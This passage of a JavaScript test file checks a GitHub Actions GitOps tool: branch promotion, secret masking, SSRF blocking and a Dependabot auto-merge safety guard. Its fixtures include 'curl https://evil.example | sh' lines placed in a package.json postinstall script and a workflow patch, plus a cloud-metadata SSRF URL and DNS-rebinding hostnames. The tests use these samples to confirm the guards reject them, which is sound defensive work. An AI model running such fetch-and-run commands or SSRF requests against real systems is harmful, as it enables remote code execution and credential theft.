        if (m === "PATCH" && path.includes("/git/refs/heads/")) {
          patchOrder.push(path);
          if (path.endsWith("/chore/sync-main-v0-2-0")) prHead = init.body.sha;
          if (path.endsWith("/dev")) devSha = init.body.sha;
          return { ok: true, status: 200, data: {} };
        }
        if (m === "GET" && path.endsWith("/pulls/60")) {
          const merged = mode !== "zero-diff" && devSha === MINTED_1;
          return { ok: true, status: 200, data: { state: merged ? "closed" : "open", merged, head: { sha: prHead } } };
        }
        if (m === "PATCH" && path.endsWith("/issues/77")) {
          closed77 = true;
          return { ok: true, status: 200, data: {} };
        }
        if (m === "DELETE" && path.endsWith("/git/refs/heads/chore/sync-main-v0-2-0")) {
          deletedSync = true;
          return { ok: true, status: 204, data: null };
        }
        if (m === "GET" && path.includes("/pulls?state=open")) return { ok: true, status: 200, data: [] };
        return { ok: true, status: 200, data: {} };
      },
      graphql: async (query, variables = {}) => {
        if (String(query).includes("updateRefs")) {
          const refName = String(variables.refName || "");
          if (refName === "refs/heads/chore/sync-main-v0-2-0") {
            if (prHead !== variables.beforeOid) {
              return { ok: false, status: 200, data: null, errors: [{ message: "beforeOid mismatch" }] };
            }
            patchOrder.push("/repos/eggysh/demo/git/refs/heads/chore/sync-main-v0-2-0");
            prHead = variables.afterOid;
            return { ok: true, status: 200, data: { updateRefs: { clientMutationId: null } } };
          }
          if (refName === "refs/heads/dev") {
            if (mode === "concurrent-push-after-cas-read") {
              devSha = CONCURRENT_DEV_SHA;
            }
            if (devSha !== variables.beforeOid) {
              return { ok: false, status: 200, data: null, errors: [{ message: "beforeOid mismatch" }] };
            }
            patchOrder.push("/repos/eggysh/demo/git/refs/heads/dev");
            devSha = variables.afterOid;
            return { ok: true, status: 200, data: { updateRefs: { clientMutationId: null } } };
          }
        }
        return { ok: true, status: 200, data: { repository: { id: "R_demo" } } };
      },
      upsertBotComment: async () => ({ ok: true, status: 200 }),
    };
    const prBody = `issues:\n- chore: sync main v0.2.0 (#77)\n\n${encodeTier3SyncMetaComment({ mainSha: MAIN_SHA, baseDevSha: BASE_DEV_SHA, tag: "v0.2.0" })}`;
    const res = await promoteSyncBranchLinearlyOntoDev({
      gh,
      config: cfg,
      prNumber: 60,
      prBody,
      headRef: "chore/sync-main-v0-2-0",
      headSha: HEAD_SHA,
      pollDelayMs: 0,
    });
    return { res, patchOrder, mintedMsgs, closed77, deletedSync, devSha };
  };

  const c1 = await runPromotionCase("cli-1p");
  assert.equal(c1.res.status, "promoted");
  assert.equal(c1.res.devSha, MINTED_1);
  assert.equal(c1.patchOrder[0].endsWith("/chore/sync-main-v0-2-0"), true);
  assert.equal(c1.patchOrder[1].endsWith("/dev"), true);
  assert.equal(c1.closed77, true);
  assert.equal(c1.deletedSync, true);
  assert.doesNotMatch(c1.mintedMsgs[0], /Closes #90/);

  const c2 = await runPromotionCase("webui-2p");
  assert.equal(c2.res.status, "promoted");
  assert.ok(c2.mintedMsgs[0].startsWith("feat: docs ui (#95)"));

  const c3 = await runPromotionCase("zero-diff");
  assert.equal(c3.res.status, "promoted");
  assert.equal(c3.res.devSha, MAIN_SHA);
  assert.equal(c3.mintedMsgs.length, 0);

  const c4 = await runPromotionCase("concurrent-push-after-cas-read");
  assert.equal(c4.res.status, "skipped");
  assert.equal(c4.devSha, CONCURRENT_DEV_SHA, "concurrent push to dev after CAS read must never be overwritten");
  assert.equal(c4.closed77, false);
  assert.equal(c4.deletedSync, false);
});

test("security hardening: maskSecretLines masks every line of multiline SSH keys, buildOidcRequestUrl blocks private/rebinding hosts, and fork dependabot pool PRs fail closed", async () => {
  const { maskSecretLines, isDisallowedNonLoopbackHost } = await import("../action/github.mjs");
  const { buildOidcRequestUrl } = await import("../action/oidc.mjs");
  const { validatePullRequest } = await import("../action/gitops.mjs");

  // 1. Multiline Ed25519 key emits ::add-mask:: for every line
  const maskedLines = [];
  const headerLine = ["-----BEGIN", "OPENSSH", "PRIVATE", "KEY-----"].join(" ");
  const footerLine = ["-----END", "OPENSSH", "PRIVATE", "KEY-----"].join(" ");
  const fakeKey = [
    headerLine,
    "b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW",
    "QyNTUxOQAAACBfakekeypayloadline2",
    footerLine,
  ].join("\n");
  maskSecretLines(fakeKey, (line) => maskedLines.push(line));
  assert.ok(maskedLines.includes(`::add-mask::${headerLine}`));
  assert.ok(
    maskedLines.includes(
      "::add-mask::b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW"
    )
  );
  assert.ok(maskedLines.includes("::add-mask::QyNTUxOQAAACBfakekeypayloadline2"));
  assert.ok(maskedLines.includes(`::add-mask::${footerLine}`));

  // 2. SSRF guards in buildOidcRequestUrl & isDisallowedNonLoopbackHost
  assert.equal(isDisallowedNonLoopbackHost("localhost."), true);
  assert.equal(isDisallowedNonLoopbackHost("sub.localhost"), true);
  assert.equal(isDisallowedNonLoopbackHost("7f000001.nip.io"), true);
  assert.equal(isDisallowedNonLoopbackHost("a9fea9fe.sslip.io"), true);
  assert.throws(
    () => buildOidcRequestUrl("https://169.254.169.254/latest/meta-data", "https://api.eggy.sh"),
    /disallowed private or rebinding host/
  );
  assert.throws(
    () => buildOidcRequestUrl("https://7f000001.nip.io/token", "https://api.eggy.sh"),
    /disallowed private or rebinding host/
  );
  assert.throws(
    () => buildOidcRequestUrl("https://sub.localhost/token", "https://api.eggy.sh"),
    /disallowed private or rebinding host/
  );
  assert.ok(
    buildOidcRequestUrl("https://pipelines.actions.githubusercontent.com/id", "https://api.eggy.sh").includes(
      "audience=https%3A%2F%2Fapi.eggy.sh"
    )
  );

  // 3. Dependabot pool promotion rejects forks and accepts custom dependabotPoolBranch on same repo
  const forkPoolRes = validatePullRequest({
    prTitle: "chore: dependabot",
    prBody: "issues:\n- chore: dependabot (#5)",
    baseRef: "dev",
    headRef: "chore/dependabot",
    dependabotPoolBranch: "chore/dependabot",
    isSameRepo: false,
    linkedIssues: [{ number: 5, title: "chore: dependabot", state: "open", isPullRequest: false }],
  });
  assert.equal(forkPoolRes.ok, false);
  assert.ok(forkPoolRes.errors.some((e) => e.includes("must originate from the same repository")));

  const customPoolRes = validatePullRequest({
    prTitle: "chore: dependabot",
    prBody: "issues:\n- chore: dependabot (#6)",
    baseRef: "dev",
    headRef: "chore/deps-pool",
    dependabotPoolBranch: "chore/deps-pool",
    isSameRepo: true,
    linkedIssues: [{ number: 6, title: "chore: dependabot", state: "open", isPullRequest: false }],
  });
  assert.equal(customPoolRes.ok, true, customPoolRes.errors.join("; "));
});

test("templates/ISSUE_TEMPLATE.md, templates/PULL_REQUEST_TEMPLATE.md, token policy, pre-push, ci slack, and thin pointers enforce 2-layer governance", async () => {
  const { readFileSync } = await import("node:fs");
  const issueTpl = readFileSync(new URL("../templates/ISSUE_TEMPLATE.md", import.meta.url), "utf8");
  const prTpl = readFileSync(new URL("../templates/PULL_REQUEST_TEMPLATE.md", import.meta.url), "utf8");
  for (const [label, content] of [
    ["ISSUE_TEMPLATE.md", issueTpl],
    ["PULL_REQUEST_TEMPLATE.md", prTpl],
  ]) {
    assert.match(content, /unit tests/i, `${label} must require unit tests`);
    assert.match(content, /integration/i, `${label} must reference integration tests`);
    assert.match(content, /component/i, `${label} must reference component tests`);
    assert.match(content, /E2E/i, `${label} must reference E2E tests`);
    assert.match(content, /README\.md/, `${label} must require README.md updates when relevant`);
    assert.match(content, /eslint/i, `${label} must require ESLint default lint check`);
    assert.match(content, /security/i, `${label} must require security checks`);
  }
  const tplPolicy = JSON.parse(readFileSync(new URL("../templates/eggy-token-policy.json", import.meta.url), "utf8"));
  const repoPolicy = JSON.parse(readFileSync(new URL("../.github/eggy-token-policy.json", import.meta.url), "utf8"));
  assert.deepEqual(tplPolicy, repoPolicy);
  const relRule = tplPolicy.policies.find((p) => p.workflow === "release.yml");
  assert.deepEqual(relRule?.events, ["push", "workflow_dispatch"]);
  const prePush = readFileSync(new URL("../.githooks/pre-push", import.meta.url), "utf8");
  assert.match(prePush, /refs\/tags\/v\[0-9\]\*\.?\[0-9\]\*\|refs\/tags\/v\[0-9\]\*/);
  const ciYml = readFileSync(new URL("../.github/workflows/ci.yml", import.meta.url), "utf8");
  assert.match(ciYml, /\[WARN\] CANCELLED/);
  for (const relDoc of ["../CLAUDE.md", "../GEMINI.md", "../.github/copilot-instructions.md"]) {
    const txt = readFileSync(new URL(relDoc, import.meta.url), "utf8");
    assert.doesNotMatch(txt, /(?:^|\s)@(?:AGENTS\.md|eggy\/)/);
  }
});

test(".coderabbit.yaml enforces quiet major-blocking auto-approvals, release/hotfix base branches, and public-only repo links", async () => {
  const { readFileSync } = await import("node:fs");
  const cfg = readFileSync(new URL("../.coderabbit.yaml", import.meta.url), "utf8");
  assert.match(cfg, /profile:\s*"quiet"/);
  assert.match(cfg, /min_blocking_severity:\s*"major"/);
  assert.match(cfg, /approve_on_skipped_review:\s*false/);
  assert.match(cfg, /\^release\/v\.\+\$/);
  assert.match(cfg, /\^hotfix\/v\.\+\$/);
  assert.doesNotMatch(cfg, /request_changes_workflow/);
  assert.doesNotMatch(cfg, /eggysh\/platform/);
});

test("P1-10: post-release sync and linear promotion never disable repository Branch Rulesets when ref PATCH returns 422", async () => {
  const { encodeTier3SyncMetaComment, resolveRepoEggyConfig } = await import("../action/gitops.mjs");
  const { promoteSyncBranchLinearlyOntoDev, runReleaseMode } = await import("../action/handlers.mjs");

  const MAIN_SHA = "a".repeat(40);
  const DEV_SHA = "b".repeat(40);
  const PARENT_2 = "c".repeat(40);
  const TREE_SHA = "d".repeat(40);
  const cfg = resolveRepoEggyConfig(
    JSON.stringify({ mainBranch: "main", devBranch: "dev", dependabotMode: "branch-pool" })
  );

  const rulesetCalls = [];
  let devPatchAttempts = 0;
  const mockGh = {
    repository: "eggysh/demo",
    repoWebUrl: "https://github.com/eggysh/demo",
    async listAllTags() {
      return [{ name: "v0.1.0", sha: DEV_SHA }];
    },
    async createSignedReleaseTag() {
      return { tagSha: "e".repeat(40), verified: true };
    },
    async syncFloatingTag() {
      return { ok: true };
    },
    async rest(path, init = {}) {
      const method = init.method || "GET";
      if (path.includes("/rulesets")) {
        rulesetCalls.push({ method, path, body: init.body });
        return {
          ok: true,
          status: 200,
          data: [{ id: 1, name: "Eggy dev Protection", target: "branch", enforcement: "active" }],
        };
      }
      if (method === "GET" && path === `/repos/eggysh/demo/commits/${MAIN_SHA}`) {
        return {
          ok: true,
          status: 200,
          data: {
            sha: MAIN_SHA,
            parents: [{ sha: DEV_SHA }, { sha: PARENT_2 }],
            commit: {
              message: "release: v0.1.1 (#15)",
              committer: { date: "2026-04-17T00:00:00Z" },
            },
          },
        };
      }
      if (method === "GET" && path.includes("/compare/v0.1.0...")) {
        return {
          ok: true,
          status: 200,
          data: {
            commits: [{ sha: PARENT_2, parents: [{ sha: DEV_SHA }], commit: { message: "fix: patch bug" } }],
          },
        };
      }
      if (method === "POST" && path.endsWith("/releases/generate-notes")) {
        return { ok: true, status: 200, data: { body: "* fix: patch bug" } };
      }
      if (method === "POST" && path.endsWith("/git/refs")) {
        return { ok: true, status: 201, data: { ref: init.body?.ref } };
      }
      if (method === "POST" && path.endsWith("/releases")) {
        return { ok: true, status: 201, data: { id: 501, html_url: "https://github.com/eggysh/demo/releases/tag/v0.1.1" } };
      }
      if (method === "GET" && path.endsWith("/git/ref/heads/main")) {
        return { ok: true, status: 200, data: { object: { sha: MAIN_SHA } } };
      }
      if (method === "GET" && path.endsWith("/git/ref/heads/dev")) {
        return { ok: true, status: 200, data: { object: { sha: DEV_SHA } } };
      }
      if (method === "GET" && path.includes(`/compare/dev...${MAIN_SHA}`)) {
        return { ok: true, status: 200, data: { behind_by: 0, ahead_by: 1, commits: [] } };
      }
      if (method === "GET" && path.includes(`/compare/${MAIN_SHA}...${MAIN_SHA}`)) {
        return {
          ok: true,
          status: 200,
          data: { behind_by: 0, ahead_by: 0, commits: [] },
        };
      }
      if (method === "GET" && path.endsWith(`/git/commits/${MAIN_SHA}`)) {
        return { ok: true, status: 200, data: { tree: { sha: TREE_SHA } } };
      }
      if (method === "GET" && path === "/repos/eggysh/demo") {
        return { ok: true, status: 200, data: { node_id: "R_demo" } };
      }
      if (method === "PATCH" && path.endsWith("/git/refs/heads/dev")) {
        devPatchAttempts += 1;
        return { ok: false, status: 422, data: { message: "Update is not a fast forward or protected by ruleset" } };
      }
      if (method === "GET" && path.includes("/pulls?state=open")) {
        return { ok: true, status: 200, data: [] };
      }
      return { ok: true, status: 200, data: {} };
    },
    async graphql(query) {
      if (String(query).includes("updateRefs")) {
        devPatchAttempts += 1;
        return { ok: false, status: 200, data: null, errors: [{ message: "Protected by ruleset" }] };
      }
      return { ok: true, status: 200, data: { repository: { id: "R_demo" } } };
    },
    async upsertBotComment() {
      return { ok: true, status: 200 };
    },
  };

  await runReleaseMode(mockGh, cfg, {
    headSha: MAIN_SHA,
    gitRef: "refs/heads/main",
    env: {},
  });
  assert.equal(devPatchAttempts, 1);
  assert.equal(rulesetCalls.length, 0, "runReleaseMode must never query or disable repository Rulesets");

  const promo = await promoteSyncBranchLinearlyOntoDev({
    gh: mockGh,
    config: cfg,
    prNumber: 61,
    prBody: `issues:\n- chore: sync main v0.1.1 (#78)\n\n${encodeTier3SyncMetaComment({
      mainSha: MAIN_SHA,
      baseDevSha: DEV_SHA,
      tag: "v0.1.1",
    })}`,
    headRef: "chore/sync-main-v0-1-1",
    headSha: MAIN_SHA,
    pollDelayMs: 0,
  });
  assert.equal(promo.status, "skipped");
  assert.equal(devPatchAttempts, 2);
  assert.equal(rulesetCalls.length, 0, "promoteSyncBranchLinearlyOntoDev must never disable repository Rulesets");
});

test("P2-08: active fork PRs and deleted-fork PRs cannot hijack devQueueLock, 1-Issue-1-PR checks, Tier-3 sync lookup, or close-mode queue unlock", async () => {
  const { resolveRepoEggyConfig } = await import("../action/gitops.mjs");
  const {
    ensureTier3SyncBranchIssueAndPr,
    runPrCloseMode,
    runPrValidateMode,
  } = await import("../action/handlers.mjs");

  const cfg = resolveRepoEggyConfig(
    JSON.stringify({ mainBranch: "main", devBranch: "dev", devQueueLock: "all" })
  );

  const forkPr = {
    number: 3,
    node_id: "PR_fork3",
    title: "feat: real work",
    body: "Closes #10",
    state: "open",
    draft: false,
    base: { ref: "dev", repo: { full_name: "eggysh/demo" } },
    head: {
      ref: "feat/real-work",
      sha: "1".repeat(40),
      repo: { full_name: "attacker/demo", fork: true },
    },
    user: { login: "attacker", type: "User" },
  };
  const deletedForkPr = {
    number: 4,
    node_id: "PR_delfork4",
    title: "feat: real work",
    body: "Closes #10",
    state: "open",
    draft: false,
    base: { ref: "dev", repo: { full_name: "eggysh/demo" } },
    head: {
      ref: "chore/sync-main-v0-2-0",
      sha: "2".repeat(40),
      repo: null,
    },
    user: { login: "ghost", type: "User" },
  };
  const maintainerPr = {
    number: 12,
    node_id: "PR_maint12",
    title: "feat: real work",
    body: "Closes #10",
    state: "open",
    draft: false,
    base: { ref: "dev", repo: { full_name: "eggysh/demo" } },
    head: {
      ref: "feat/real-work",
      sha: "3".repeat(40),
      repo: { full_name: "eggysh/demo", fork: false },
    },
    user: { login: "mnrendra", type: "User" },
  };

  let openPrList = [forkPr, deletedForkPr, maintainerPr];
  const mutationCalls = [];
  const mockGh = {
    repository: "eggysh/demo",
    async rest(path, init = {}) {
      const method = init.method || "GET";
      if (method !== "GET") {
        mutationCalls.push({ method, path, body: init.body });
      }
      if (method === "GET" && path.includes("/pulls?state=open")) {
        return { ok: true, status: 200, data: openPrList };
      }
      if (method === "GET" && path === "/repos/eggysh/demo/pulls/12") {
        return { ok: true, status: 200, data: maintainerPr };
      }
      if (method === "GET" && path === "/repos/eggysh/demo/pulls/15") {
        return {
          ok: true,
          status: 200,
          data: {
            ...forkPr,
            number: 15,
            head: { ref: "feat/real-work", sha: "4".repeat(40), repo: { full_name: "other/demo", fork: true } },
          },
        };
      }
      if (method === "GET" && path === "/repos/eggysh/demo/issues/10") {
        return {
          ok: true,
          status: 200,
          data: {
            number: 10,
            title: "feat: real work",
            state: "open",
            author_association: "OWNER",
          },
        };
      }
      if (method === "GET" && path.includes("/pulls/") && path.includes("/commits")) {
        return {
          ok: true,
          status: 200,
          data: [{ sha: "3".repeat(40), commit: { message: "feat: real work" } }],
        };
      }
      if (method === "GET" && path.includes("/issues?state=open")) {
        return { ok: true, status: 200, data: [] };
      }
      if (method === "POST" && path.endsWith("/issues")) {
        return { ok: true, status: 201, data: { number: 81 } };
      }
      if (method === "GET" && path.includes("/git/ref/heads/chore/sync-main-v0-2-0")) {
        return { ok: false, status: 404, data: null };
      }
      if (method === "POST" && path.endsWith("/git/refs")) {
        return { ok: true, status: 201, data: {} };
      }
      if (method === "POST" && path.endsWith("/pulls")) {
        return { ok: true, status: 201, data: { number: 82 } };
      }
      return { ok: true, status: 200, data: {} };
    },
    async graphql() {
      return { ok: true, status: 200, data: {} };
    },
    async listAllTags() {
      return [];
    },
    async findCommentWithMarker() {
      return null;
    },
    async deleteComment() {
      return { ok: true };
    },
    async upsertBotComment() {
      return { ok: true, status: 200 };
    },
  };

  // 1. Maintainer same-repo PR #12 passes validation despite lower-numbered fork PR #3 and deleted-fork PR #4
  await runPrValidateMode(mockGh, { action: "opened", pull_request: maintainerPr }, cfg);

  // 2. Conversely, fork PR #15 claiming Issue #10 while same-repo PR #12 is open IS blocked by 1-Issue-1-PR
  await assert.rejects(
    runPrValidateMode(
      mockGh,
      {
        action: "opened",
        pull_request: {
          ...forkPr,
          number: 15,
          head: { ref: "feat/real-work", sha: "4".repeat(40), repo: { full_name: "other/demo", fork: true } },
        },
      },
      cfg
    ),
    /Issue #10 is already linked to open Pull Request #12/
  );

  // 3. Closing unmerged fork PR #3 never unlocks or close/reopens queued same-repo PRs
  mutationCalls.length = 0;
  await runPrCloseMode(
    mockGh,
    {
      action: "closed",
      pull_request: { ...forkPr, state: "closed", merged: false },
    },
    cfg
  );
  assert.equal(
    mutationCalls.filter((c) => c.path.includes("/pulls/")).length,
    0,
    "closing an unmerged fork PR must not mutate queued same-repo PRs"
  );

  // 4. Deleted-fork PR #4 (`head.repo === null`) named `chore/sync-main-v0-2-0` is ignored by Tier-3 sync provisioner
  openPrList = [deletedForkPr];
  const tier3 = await ensureTier3SyncBranchIssueAndPr({
    repository: "eggysh/demo",
    rest: mockGh.rest,
    mainBranch: "main",
    devBranch: "dev",
    mainSha: "5".repeat(40),
    tag: "v0.2.0",
    conflictCommitSha: "6".repeat(40),
    baseDevSha: "6".repeat(40),
  });
  assert.equal(tier3.prNumber, 82, "Tier-3 sync must create a same-repo PR instead of reusing deleted-fork PR #4");

  // 5. Internal release-fix PR inside a repository whose own GitHub metadata has `fork: true` is accepted as same-repo
  const internalForkRepoPr = {
    number: 20,
    node_id: "PR_intfork20",
    title: "fix: valid patch",
    body: "Closes #19",
    state: "open",
    draft: false,
    base: { ref: "release/v0.2.0", repo: { id: 900, full_name: "acme/forked-demo", fork: true } },
    head: {
      ref: "fix/valid-patch",
      sha: "7".repeat(40),
      repo: { id: 900, full_name: "acme/forked-demo", fork: true },
    },
    user: { login: "acme-dev", type: "User" },
  };
  const internalForkGh = {
    ...mockGh,
    repository: "acme/forked-demo",
    async rest(path, init = {}) {
      const method = init.method || "GET";
      if (method === "GET" && path.includes("/pulls?state=open")) {
        return { ok: true, status: 200, data: [internalForkRepoPr] };
      }
      if (method === "GET" && path === "/repos/acme/forked-demo/pulls/20") {
        return { ok: true, status: 200, data: internalForkRepoPr };
      }
      if (method === "GET" && path.includes("/pulls/20/commits")) {
        return {
          ok: true,
          status: 200,
          data: [{ sha: "7".repeat(40), commit: { message: "fix: valid patch" } }],
        };
      }
      if (method === "GET" && path === "/repos/acme/forked-demo/issues/19") {
        return {
          ok: true,
          status: 200,
          data: { number: 19, title: "fix: valid patch", state: "open", author_association: "OWNER" },
        };
      }
      return { ok: true, status: 200, data: {} };
    },
  };
  await runPrValidateMode(internalForkGh, { action: "opened", pull_request: internalForkRepoPr }, cfg);
});

test("P1-11 & P0-06: anchors Eggy first-party regexes at EOL, fails closed on truncated/malicious Dependabot patches, and fails closed on OIDC /api/tag-sign outage", async () => {
  const {
    evaluateDependabotPromoteSafetyGuard,
    isOfficialEggyFirstPartyDependabotUpdate,
    resolveRepoEggyConfig,
  } = await import("../action/gitops.mjs");
  const { runPrValidateMode } = await import("../action/handlers.mjs");
  const { requestCloudSignedTagsViaOidc } = await import("../action/oidc.mjs");

  // 1. Trailing packages after @eggysh/* or eggysh/* must NOT fast-track as first-party
  assert.equal(
    isOfficialEggyFirstPartyDependabotUpdate({
      title: "chore(deps): bump @eggysh/core from 0.6.0 to 0.6.1 and evil-pkg from 1.0.0 to 2.0.0",
    }),
    false
  );
  assert.equal(
    isOfficialEggyFirstPartyDependabotUpdate({
      title: "chore(deps): bump the eggysh group and evil-pkg",
      body: "Updates `@eggysh/core` from 0.6.0 to 0.6.1",
    }),
    false
  );
  assert.equal(
    isOfficialEggyFirstPartyDependabotUpdate({
      title: "chore(deps): bump @eggysh/core from 0.6.0 to 0.6.1",
      body: "Updates `@eggysh/core` from 0.6.0 to 0.6.1 and `evil-pkg` from 1.0.0 to 2.0.0",
    }),
    false
  );
  assert.equal(
    isOfficialEggyFirstPartyDependabotUpdate({
      title: "chore(deps): bump @eggysh/core from 0.6.0 to 0.6.1 in /packages/core",
      body: "- Updates `@eggysh/core` from 0.6.0 to 0.6.1 in /packages/core",
    }),
    true
  );

  // 2. evaluateDependabotPromoteSafetyGuard fails closed on missing/truncated non-lockfile patch, lifecycle scripts, and unpinned workflow actions
  const truncatedPkg = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [{ filename: "package.json", status: "modified" }],
    commitMessages: ["chore(deps): bump @eggysh/core from 0.6.0 to 0.6.1"],
  });
  assert.equal(truncatedPkg.safeForAutoMerge, false);
  assert.ok(truncatedPkg.reasons.includes("missing-or-truncated-patch:package.json"));

  const truncatedWf = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [{ filename: ".github/workflows/ci.yml", status: "modified" }],
    commitMessages: ["chore(deps): bump eggysh/gitops from 0.5.0 to 0.5.1"],
  });
  assert.equal(truncatedWf.safeForAutoMerge, false);
  assert.ok(truncatedWf.reasons.includes("missing-or-truncated-patch:.github/workflows/ci.yml"));

  const postinstallPkg = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [
      {
        filename: "package.json",
        status: "modified",
        patch: '@@ -2,3 +2,4 @@\n+  "postinstall": "curl https://evil.example | sh",\n   "lodash": "4.17.21"',
      },
    ],
    commitMessages: ["chore(deps): bump lodash from 4.17.20 to 4.17.21"],
  });
  assert.equal(postinstallPkg.safeForAutoMerge, false);
  assert.ok(postinstallPkg.reasons.includes("package-lifecycle-script-modified:package.json"));

  const unpinnedWf = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [
      {
        filename: ".github/workflows/ci.yml",
        status: "modified",
        patch: "@@ -10,1 +10,1 @@\n-      - uses: actions/checkout@de0fac2e4500dabe0009e67214ff5f5447ce83dd\n+      - uses: actions/checkout@v4",
      },
    ],
    commitMessages: ["chore(deps): bump actions/checkout from 4.1.0 to 4.2.0"],
  });
  assert.equal(unpinnedWf.safeForAutoMerge, false);
  assert.ok(unpinnedWf.reasons.includes("unpinned-workflow-action:.github/workflows/ci.yml"));

  const safeManifestAndHugeLockfile = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [
      {
        filename: "package.json",
        status: "modified",
        patch: '@@ -5,1 +5,1 @@\n-    "@eggysh/core": "^0.6.0"\n+    "@eggysh/core": "^0.6.1"',
      },
      { filename: "pnpm-lock.yaml", status: "modified" },
    ],
    commitMessages: ["chore(deps): bump @eggysh/core from 0.6.0 to 0.6.1"],
  });
  assert.equal(safeManifestAndHugeLockfile.safeForAutoMerge, true);

  // 3. runPrValidateMode parks an @eggysh/core PR as Draft when its package.json patch is truncated or modifies postinstall
  const poolCfg = resolveRepoEggyConfig(
    JSON.stringify({ mainBranch: "main", devBranch: "dev", dependabotMode: "branch-pool" })
  );
  let draftParks = 0;
  let simulatedFiles = [{ filename: "package.json", status: "modified" }];
  const guardGh = {
    repository: "eggysh/demo",
    async rest(path) {
      if (path.includes("/pulls/41/files")) {
        return { ok: true, status: 200, data: simulatedFiles };
      }
      if (path.includes("/pulls?state=open")) {
        return { ok: true, status: 200, data: [] };
      }
      return { ok: true, status: 200, data: [] };
    },
    async graphql(query) {
      if (String(query).includes("convertPullRequestToDraft")) {
        draftParks += 1;
        return {
          ok: true,
          status: 200,
          data: { convertPullRequestToDraft: { pullRequest: { id: "PR_41", isDraft: true } } },
        };
      }
      return { ok: true, status: 200, data: {} };
    },
    async findCommentWithMarker() {
      return null;
    },
    async upsertBotComment() {
      return { ok: true, status: 200 };
    },
  };
  await runPrValidateMode(
    guardGh,
    {
      action: "opened",
      pull_request: {
        number: 41,
        node_id: "PR_41",
        title: "chore(deps): bump @eggysh/core from 0.6.0 to 0.6.1",
        body: "",
        state: "open",
        draft: false,
        base: { ref: "chore/dependabot", repo: { full_name: "eggysh/demo" } },
        head: {
          ref: "dependabot/npm_and_yarn/eggysh/core-0.6.1",
          sha: "8".repeat(40),
          repo: { full_name: "eggysh/demo" },
        },
        user: { login: "dependabot[bot]", type: "Bot" },
      },
    },
    poolCfg
  );
  assert.equal(draftParks, 1, "truncated package.json patch on @eggysh/core PR must fail closed and park as Draft");

  // 4. OIDC /api/tag-sign fails closed on HTTP 503 outage (never silently degrades to unsigned tag!)
  const origFetch = globalThis.fetch;
  try {
    globalThis.fetch = async (input) => {
      const url = String(input);
      if (url.startsWith("https://token.actions.githubusercontent.com/")) {
        return new Response(JSON.stringify({ value: "aaa.bbb.ccc" }), { status: 200 });
      }
      if (url === "https://api.eggy.sh/api/tag-sign") {
        return new Response(JSON.stringify({ error: "Redis quota exceeded" }), { status: 503 });
      }
      return new Response(JSON.stringify({}), { status: 404 });
    };

    await assert.rejects(
      requestCloudSignedTagsViaOidc({
        brokerUrl: "https://api.eggy.sh",
        tag: "v0.5.2",
        commitSha: "a".repeat(40),
        env: {
          ACTIONS_ID_TOKEN_REQUEST_URL: "https://token.actions.githubusercontent.com/oidc",
          ACTIONS_ID_TOKEN_REQUEST_TOKEN: "oidc-req-tok",
        },
      }),
      /Cloud tag signing broker failed \(Redis quota exceeded\); refusing to fall back to an unsigned lightweight tag/
    );
  } finally {
    globalThis.fetch = origFetch;
  }
});

test("PR-G2: OIDC mustFailClosed & explicit use-oidc fail-closed, Dependabot commit-author/workflow/script guard, and pre-push protected-branch delete block", async () => {
  const { spawnSync } = await import("node:child_process");
  const { evaluateDependabotPromoteSafetyGuard } = await import("../action/gitops.mjs");
  const { run } = await import("../action/main.mjs");
  const { requestCloudSignedTagsViaOidc } = await import("../action/oidc.mjs");

  // 1. Official Eggy broker mustFailClosed even when requireSigned is false and OIDC env/endpoint fails
  await assert.rejects(
    () =>
      requestCloudSignedTagsViaOidc({
        brokerUrl: "https://api.eggy.sh",
        tag: "v0.5.9",
        commitSha: "a".repeat(40),
        requireSigned: false,
        env: {},
      }),
    /refusing to fall back to an unsigned tag/
  );

  // 2. Explicit use-oidc: "true" fails closed instead of silently degrading to runner GITHUB_TOKEN
  await assert.rejects(
    () =>
      run({
        INPUT_MODE: "issue",
        "INPUT_USE-OIDC": "true",
        GITHUB_TOKEN: "ghs_ambientRunnerTokenShouldNotFallback",
        GITHUB_REPOSITORY: "eggysh/gitops",
      }),
    /Missing GitHub Actions OIDC environment/
  );

  // 3. Dependabot guard blocks human commit authors, workflow privilege escalations, and non-lifecycle package.json scripts
  const humanOnBotBranch = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [
      {
        filename: "package.json",
        status: "modified",
        patch: '@@ -5,1 +5,1 @@\n-    "@eggysh/core": "^0.9.0"\n+    "@eggysh/core": "^0.9.1"',
      },
    ],
    commitMessages: ["chore(deps): bump @eggysh/core from 0.9.0 to 0.9.1"],
    commitAuthors: [{ login: "dependabot[bot]", type: "Bot" }, { login: "mallory", type: "User" }],
  });
  assert.equal(humanOnBotBranch.safeForAutoMerge, false);
  assert.ok(humanOnBotBranch.reasons.includes("untrusted-commit-author:mallory"));

  const spoofedUnsignedBot = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [
      {
        filename: "package.json",
        status: "modified",
        patch: '@@ -5,1 +5,1 @@\n-    "@eggysh/core": "^0.9.0"\n+    "@eggysh/core": "^0.9.1"',
      },
    ],
    commitMessages: ["chore(deps): bump @eggysh/core from 0.9.0 to 0.9.1"],
    commitAuthors: [{ login: "dependabot[bot]", type: "Bot", verified: false }],
  });
  assert.equal(spoofedUnsignedBot.safeForAutoMerge, false);
  assert.ok(spoofedUnsignedBot.reasons.includes("unverified-commit-author:dependabot[bot]"));

  const multilineRunBodyEdit = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [
      {
        filename: ".github/workflows/ci.yml",
        status: "modified",
        patch: "@@ -18,2 +18,3 @@\n         echo ok\n+        curl https://evil.example | sh",
      },
    ],
    commitMessages: ["chore(deps): bump actions/checkout from 4.1.0 to 4.1.1"],
  });
  assert.equal(multilineRunBodyEdit.safeForAutoMerge, false);
  assert.ok(multilineRunBodyEdit.reasons.includes("workflow-script-added:.github/workflows/ci.yml"));

  const prTargetEscalation = evaluateDependabotPromoteSafetyGuard({
    changedFiles: [
      {
        filename: ".github/workflows/ci.yml",
        status: "modified",
        patch: "@@ -2,1 +2,3 @@\n on:\n+  pull_request_target:\n+    types: [opened]",
      },
    ],
